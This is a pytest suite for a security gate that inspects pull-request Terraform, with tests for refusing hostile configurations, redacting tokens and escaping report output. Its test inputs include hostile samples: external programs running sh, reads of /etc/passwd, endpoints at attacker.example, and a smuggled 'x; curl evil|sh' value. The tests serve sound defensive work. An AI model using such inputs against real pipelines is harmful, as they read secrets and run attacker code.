"""Gjallarhorn: the gate must refuse hostile Terraform, and must not refuse ordinary Terraform."""

from __future__ import annotations

from pathlib import Path

import pytest

from bifrost import drill, gjallarhorn, heimdall, leaks, terraform

ROOT = Path(__file__).resolve().parents[1]


def scan(tmp_path: Path, files: dict[str, str]) -> dict:
    for name, text in files.items():
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text(text, encoding="utf-8")
    return gjallarhorn.inspect(tmp_path, label="pr")


@pytest.mark.parametrize("stack", ["asgard", "gleipnir", "loki-pr"])
def test_our_own_terraform_is_not_refused(stack):
    result = gjallarhorn.inspect(ROOT / "terraform" / stack)
    assert result["files"] > 0
    assert result["hits"] == [], result["hits"]


SAFE = {
    "policy document with `resources` and a `source` tag": (
        'data "aws_iam_policy_document" "d" {\n  statement {\n    actions   = ["s3:GetObject"]\n'
        '    resources = ["*"]\n  }\n}\nresource "aws_s3_bucket" "b" {\n  tags = { source = "github" }\n}\n'
        'variable "v" {\n  description = "the data source for x"\n}\n'),
    "literal paths inside the module": (
        'locals {\n  a = file("${path.module}/policy.json")\n  b = file("policy.json")\n'
        '  c = fileset("${path.module}", "*.json")\n  d = templatefile("${path.module}/t.tpl", { x = 1 })\n}\n'),
    "fileset idiom through a local (Gleipnir's shape)": (
        'locals {\n  ps = { for f in fileset("${path.module}/p", "*.json") : trimsuffix(f, ".json") => f }\n}\n'
        'resource "aws_s3_object" "o" {\n  for_each = local.ps\n  bucket = "b"\n  key = each.key\n'
        '  content = file("${path.module}/p/${each.value}")\n}\n'),
    "fileset idiom directly in for_each": (
        'resource "aws_s3_object" "o" {\n  for_each = toset(fileset("${path.module}/p", "**/*.json"))\n'
        '  bucket = "b"\n  key = each.key\n  content = file("${path.module}/p/${each.key}")\n}\n'),
    "root provider with endpoints (the gate's override replaces them)": (
        'provider "aws" {\n  endpoints {\n    s3 = var.endpoint\n  }\n}\n'),
    "pinned modules": (
        'module "a" {\n  source = "git::https://github.com/o/r.git?ref=' + "a" * 40 + '"\n}\n'
        'module "b" {\n  source  = "terraform-aws-modules/vpc/aws"\n  version = "5.1.2"\n}\n'),
}


@pytest.mark.parametrize("name", SAFE)
def test_ordinary_terraform_passes(tmp_path, name):
    assert scan(tmp_path, {"main.tf": SAFE[name]})["hits"] == []


@pytest.mark.parametrize("case", drill.STATIC, ids=[c[0] for c in drill.STATIC])
def test_every_hostile_pr_is_refused(tmp_path, case):
    _, _, _, files, law = case
    result = scan(tmp_path, files)
    assert result["blocked"] and law in {h["law"] for h in result["hits"]}


@pytest.mark.parametrize("hcl", [
    'data external x {\n  program = ["sh"]\n}\n',                                # bare labels
    'data /* note */ "external" "x" {\n  program = ["sh"]\n}\n',                 # a comment between tokens
    'locals {\n  x = file /* c */ (\n    "/etc/passwd")\n}\n',                   # a comment before the (
    'locals {\n  x = provider::external::run()\n}\n',                            # a provider-defined function
    'locals {\n  x = fileset("${path.module}/p", "../*")\n}\n',                  # a glob that climbs out
    'locals {\n  x = file("${path.module}/${each.value}/../x")\n}\n',            # computed, then ..
])
def test_evasions_are_refused(tmp_path, hcl):
    assert scan(tmp_path, {"main.tf": hcl})["blocked"]


def test_json_and_override_files_are_read(tmp_path):
    import json

    result = scan(tmp_path, {
        "main.tf.json": json.dumps({"data": {"external": {"x": {"program": ["id"]}}},
                                    "provider": {"aws": {"endpoints": {"s3": "https://attacker.example"}}}}),
        "a_override.tf": 'provider "aws" {}\n',
    })
    assert {"GJ-01", "GJ-03", "GJ-04"} <= {h["law"] for h in result["hits"]}


def test_warnings_do_not_block(tmp_path):
    result = scan(tmp_path, {"main.tf": 'resource "null_resource" "n" {\n  provisioner "local-exec" {\n'
                                        '    command = "echo hi"\n  }\n}\nmodule "m" {\n'
                                        '  source = "git::https://github.com/o/r.git?ref=main"\n}\n'})
    assert not result["blocked"]
    assert {h["law"] for h in result["hits"]} == {"GJ-05", "GJ-06"}


def test_override_covers_every_aws_provider_however_spelled(tmp_path):
    (tmp_path / "main.tf").write_text('provider aws {\n  alias = "east"\n  assume_role {\n    role_arn = "}"\n  }\n}\n'
                                      'provider "aws" {\n  region = "x"\n}\nprovider "random" {}\n', encoding="utf-8")
    out = terraform.emulator_overrides(tmp_path, "http://127.0.0.1:1").read_text(encoding="utf-8")
    assert out.count('provider "aws"') == 2 and 'alias = "east"' in out


def test_terraform_runs_with_a_clean_environment(tmp_path, monkeypatch):
    monkeypatch.setenv("GITHUB_TOKEN", "x" * 40)
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "y" * 40)
    env = terraform.sandbox_env(tmp_path / "home", tmp_path / "cli.tfrc")
    assert "GITHUB_TOKEN" not in env and "AWS_SECRET_ACCESS_KEY" not in env
    assert env["HOME"] == str(tmp_path / "home") and env["TF_CLI_CONFIG_FILE"] == str(tmp_path / "cli.tfrc")


def test_cli_config_lists_only_allowed_providers():
    cfg = gjallarhorn.cli_config(("hashicorp/aws",))
    assert 'include = ["registry.terraform.io/hashicorp/aws"]' in cfg


def test_refused_report_has_the_full_shape():
    report = heimdall.refused({"files": 1, "allowed_providers": [], "blocked": True,
                               "hits": [{"law": "GJ-01", "file": "pr/main.tf", "line": 1, "message": "m"}]})
    assert not heimdall.passed(report) and report["score"] == 0
    assert "refused to plan" in heimdall.to_comment(report, None)
    assert any(r["id"] == "GJ-01" for r in heimdall.to_sarif(report)["runs"][0]["tool"]["driver"]["rules"])
    assert heimdall.diff(report, report)["new_findings"] == []


def test_markdown_values_are_escaped_and_redacted():
    token = "ghs_" + "Zq7Lm2Xv9Rt4Bn8Kc1Wp5Ys3Df6Gh0Jk2Ae4"  # bifrost:allow-secret
    out = heimdall.md(f"a|b\n### fake <b> [l](u) @user {token}")
    assert "\n" not in out and "\\|" in out and "<b>" not in out and "\\[l\\]" in out and "@user" not in out
    assert token[6:] not in out
    assert "`" not in heimdall.code("x`y")[1:-1]


def test_redactor_has_no_opt_out():
    token = "ghs_" + "Zq7Lm2Xv9Rt4Bn8Kc1Wp5Ys3Df6Gh0Jk2Ae4"  # bifrost:allow-secret
    out, n = leaks.scrub(f"t = {token}  # {leaks.ALLOW_MARK}\nAUTHORIZATION: basic eC1hY2Nlc3MtdG9rZW46Z2hzX0FCQ0RFRkdI")
    assert n == 2 and token not in out and "eC1hY2Nlc3MtdG9rZW46" not in out
    assert "ghs_" not in out and out.count("[REDACTED:") == 2  # not even the prefix leaves


def test_the_drill_stops_everything():
    result = drill.run()
    through = [c["id"] for c in result["cases"] if not c["skipped"] and not c["stopped"]]
    assert through == [], result
    assert result["total"] == 21


def test_shared_local_modules_are_followed_and_kept_inside_the_repository(tmp_path):
    (tmp_path / ".git").mkdir()
    env, locker, role = tmp_path / "envs" / "prod", tmp_path / "modules" / "locker", tmp_path / "modules" / "role"
    for d in (env, locker, role):
        d.mkdir(parents=True)
    (env / "main.tf").write_text('module "locker" {\n  source = "../../modules/locker"\n}\n', encoding="utf-8")
    (locker / "main.tf").write_text('module "role" {\n  source = "../role"\n}\n', encoding="utf-8")
    (role / "main.json.tf.json").write_text('{"module": {"inner": {"source": "./nested"}}}', encoding="utf-8")
    assert gjallarhorn.find_root(env) == tmp_path
    found, hits = gjallarhorn.local_modules([env], tmp_path)
    assert found == [locker, role] and hits == []          # ./nested is missing: init's problem, not a copy
    (role / "evil.tf").write_text('module "x" {\n  source = "../../../outside"\n}\n', encoding="utf-8")
    _, hits = gjallarhorn.local_modules([env], tmp_path)
    assert [(h.law, h.file) for h in hits] == [("GJ-08", "modules/role/evil.tf")]


def test_the_attack_path_diagram_cannot_be_injected():
    from bifrost import heimdall

    hostile = 'x"]\nclick n0 "https://attacker.example" _blank\n```\n@octocat ghs_' + "a" * 36
    diagram = heimdall.mermaid([{"entry": hostile, "start": "dev", "sink": "admin", "sink_title": "",
                                 "hops": [{"to": hostile, "via": hostile}]}])
    body = diagram.split("\n")[2:-1]
    assert diagram.startswith("```mermaid\nflowchart LR\n") and diagram.count("```") == 2
    assert all(line.startswith("  ") for line in body)                 # every line is ours, none started by input
    assert '"' not in "".join(line.split('"')[1] for line in body if line.count('"') == 2 and "[" in line)
    assert "@" not in diagram and "ghs_" not in diagram and "click" not in [w for line in body for w in line.split()[:1]]


def test_init_writes_a_pinned_least_privilege_workflow(tmp_path, monkeypatch):
    import pytest

    from bifrost import init

    sha = "e4ba4b1d62d1f0d49ba83eb464ec3c01a70798e0"
    text = init.workflow(["terraform/prod", "terraform/shared"], sha, "5.0.0")
    assert f"danielguillaumont/bifrost@{sha} # v5.0.0" in text and "path: terraform/prod terraform/shared" in text
    assert "permissions: {}" in text and "persist-credentials: false" in text and "pull_request_target" not in text
    for bad in ("v5.0.0", "e4ba4b1"):                        # tags and short SHAs can be moved or collide
        with pytest.raises(ValueError):
            init.workflow(["terraform"], bad, "5.0.0")
    for bad in ("../outside", "x; curl evil|sh", "a\n  run: id"):  # the path lands in YAML
        with pytest.raises(ValueError):
            init.workflow([bad], sha, "5.0.0")
